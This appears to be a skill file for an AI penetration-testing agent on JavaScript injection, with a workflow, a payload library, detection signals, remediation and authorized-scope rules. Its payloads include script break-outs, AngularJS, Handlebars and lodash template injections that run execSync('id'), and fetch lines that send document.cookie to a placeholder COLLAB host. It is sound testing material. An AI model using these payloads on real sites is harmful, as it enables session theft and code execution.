---
skill: javascript-injection
name: JavaScript Injection Testing
version: 1.0.0
category: injection
severity: high
owasp: [A03:2021]
cwe: [CWE-79, CWE-94, CWE-95]
tags: [vapt, injection, javascript, client-side, eval]
inputs: [target, endpoints, parameter, js_files]
outputs: [findings.json, poc/, evidence/]
---

# JavaScript Injection

## Purpose
Detect injection of JavaScript code into contexts where it is evaluated —
JS string literals in `<script>`, `eval`, `Function`, `setTimeout(string)`,
`setInterval(string)`, `postMessage` handlers, client-side template engines,
and JSONP callbacks.

## When to Use
- Parameters reflected inside `<script>` blocks.
- `eval` / `Function` / `setTimeout(string)` sinks reachable from input.
- Client-side template engines (AngularJS, Handlebars, EJS, lodash templates).
- JSONP endpoints (`?callback=`) or JSON `Content-Type: application/javascript`.
- `postMessage` handlers that `eval` the received data.
- Browser extensions / Electron apps with `eval`.

## Preconditions & Signals
- Input appears inside a `<script>` block in the response.
- `eval`/`Function` present in JS files.
- JSONP endpoint with attacker-controlled `callback`.
- Client-side template rendered from input.
- `postMessage` handler without origin check that executes data.

## Agent Workflow
1. **Identify JS reflection points** — params appearing in `<script>`
   blocks, JS files, or JSONP responses.
2. **Determine context** — is it inside:
   - JS string (`var x = "INPUT"`)
   - JS code (`var x = INPUT`)
   - JS template literal (`` var x = `INPUT` ``)
   - JSON value (in a JS response)
   - JSONP callback name
   - `eval`/`Function`/`setTimeout(string)` argument
3. **Break out of string context** — `";alert(1)//`, `';alert(1)//`,
   `` `;alert(1)// ``, `\`;alert(1)//`.
4. **Inject code context** — direct `alert(1)`.
5. **JSONP callback injection** — `?callback=alert(1)//`.
6. **Template engine injection** — AngularJS `{{constructor.constructor('alert(1)')()}}`,
   Handlebars `{{#with "s" as |string|}}...`, lodash
   `<%= global.process.mainModule.require('child_process').execSync('id') %>`.
7. **`postMessage` → `eval`** — send `alert(1)` via `postMessage`.
8. **Confirm execution** — headless browser with DOM instrumentation.
9. **Evidence** — request/response, browser console, OOB callback.

## Payload Library

**JS string break-out (double-quoted)**
```
";alert(1)//
";alert(document.domain)//
";fetch('https://COLLAB/?c='+document.cookie)//
```

**JS string break-out (single-quoted)**
```
';alert(1)//
';alert(document.domain)//
```

**JS template literal break-out**
```
`;alert(1)//
${alert(1)}
```

**JS string break-out with newline**
```
%0aalert(1)//
%0d%0aalert(1)//
```

**JS code context**
```
alert(1)
alert(document.domain)
fetch('https://COLLAB/?c='+document.cookie)
```

**JSONP callback**
```
?callback=alert(1)//
?callback=alert(1);//
?callback=foo;alert(1)//
```

**JSON value context (if evaluated)**
```json
{"x": "alert(1)"}
{"x": "\"};alert(1);//"}
```

**`eval` sink via input**
```
1);alert(1);//
1');alert(1);//
1});alert(1);//
```

**AngularJS template injection**
```
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
{{a=toString().constructor.prototype;a.charAt='';[].join(a,'alert(1)')}}
```

**Handlebars injection**
```
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

**Lodash template injection**
```
<%= global.process.mainModule.require('child_process').execSync('id') %>
```

**`postMessage` → `eval`**
```html
<iframe src="https://target/page"></iframe>
<script>
  frames[0].postMessage("alert(1)", "*");
</script>
```

**DOM-based `eval` via `location.hash`**
```
#alert(1)
#fetch('https://COLLAB/?c='+document.cookie)
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Payload executes in headless browser | JS injection confirmed |
| `window.__xss` set | Confirmed |
| OOB callback | Confirmed |
| Template expression evaluated | Confirmed |
| JSONP callback executes | Confirmed |
| Payload reflected but syntax error | Reflection point, not confirmed |

## False Positives
- Payload inside JSON with `Content-Type: application/json` and parsed
  with `JSON.parse` — not executed.
- Payload HTML-encoded.
- CSP blocks execution.
- Template engine sandboxed.

## Tooling
`Burp Suite` (Repeater), `Playwright`/`Puppeteer` (DOM instrumentation),
`interactsh-client`, `semgrep` (eval/sink rules), `nuclei -t xss`,
`tplmap` (template injection).

## Reporting
Endpoint, parameter, JS context, payload, browser evidence, impact
(session theft, account takeover, RCE in Electron/template contexts),
CVSS.

## Remediation
- Never use `eval`/`Function`/`setTimeout(string)` with user input.
- Use `JSON.parse` for JSON, not `eval`.
- Context-aware JS encoding (JS string encoder, JSON encoder).
- Avoid client-side template engines with user input; use auto-escaping
  templates.
- CSP with `script-src 'self'` and nonces.
- Validate `postMessage` origin and shape.

## Safety & Rules
- Authorized scope only.
- Use `alert(document.domain)` or OOB canary.
- Do not exfiltrate real cookies.
- Do not execute destructive JS (e.g. `localStorage.clear()` on real users).
- Test in a clean browser profile.
- Log every payload.

## References
- OWASP: "Cross Site Scripting Prevention Cheat Sheet"
- CWE-79 / CWE-94 / CWE-95
- PortSwigger: "JavaScript injection"
- PortSwigger: "Client-side template injection"